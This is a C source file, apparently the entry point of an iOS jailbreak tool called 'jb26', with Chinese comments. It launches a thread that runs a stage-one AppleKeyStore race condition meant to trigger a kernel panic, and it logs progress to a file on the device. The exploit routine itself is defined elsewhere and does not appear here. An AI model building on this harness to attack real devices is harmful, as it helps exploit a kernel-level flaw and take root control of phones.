// jb26 :: 执行入口（纯 C 版）
//
// 为什么不用 ObjC/UIKit：在 Linux 上用 ld64.lld 交叉链接时，ObjC 的
// __DATA,__cfstring / __objc_const 重定位会报
// "INVALID relocation has width 8 bytes, but must be 0 bytes"，
// 而我们的目标只是把 stage1 的竞态跑起来 —— 纯 C 就够了，链接干净。
//
// 存活策略：iOS 的 launch watchdog 大约 20 秒会杀"没完成启动"的 App，
// 所以这里不追求长命：竞态在 15 秒量级内跑完（AKS_ITERATIONS=20000）。
// 真正需要长驻的是越狱后的守护进程，那时已经有 root 了，另说。
#include "exploit.h"

#include <pthread.h>
#include <stdarg.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>

jb26_state_t g_jb26_state = JB26_IDLE;

static FILE *g_logf = NULL;

void jb26_log(const char *fmt, ...)
{
    va_list ap;
    char buf[1024];
    va_start(ap, fmt);
    vsnprintf(buf, sizeof(buf), fmt, ap);
    va_end(ap);

    fprintf(stderr, "[jb26] %s\n", buf);

    if (!g_logf) {
        g_logf = fopen("/var/mobile/Documents/jb26.log", "a");
    }
    if (g_logf) {
        fprintf(g_logf, "%s\n", buf);
        fflush(g_logf);
    }
}

static void *race_thread(void *arg)
{
    (void)arg;
    jb26_log("stage1: AppleKeyStore 竞态开始（命中即 panic，属预期）");
    aks_race_run();
    jb26_log("stage1 结束：这一轮没命中");
    return NULL;
}

int main(int argc, char *argv[])
{
    (void)argc;
    (void)argv;

    printf("jb26: stage1 starting, expect a panic\n");
    fflush(stdout);

    pthread_t tid;
    if (pthread_create(&tid, NULL, race_thread, NULL) != 0) {
        jb26_log("线程起不来，改在主线程跑");
        aks_race_run();
        return 0;
    }

    // 主线程挂着，别让进程提前退出（竞态线程还在跑）
    for (;;) {
        sleep(1);
    }
    return 0;
}
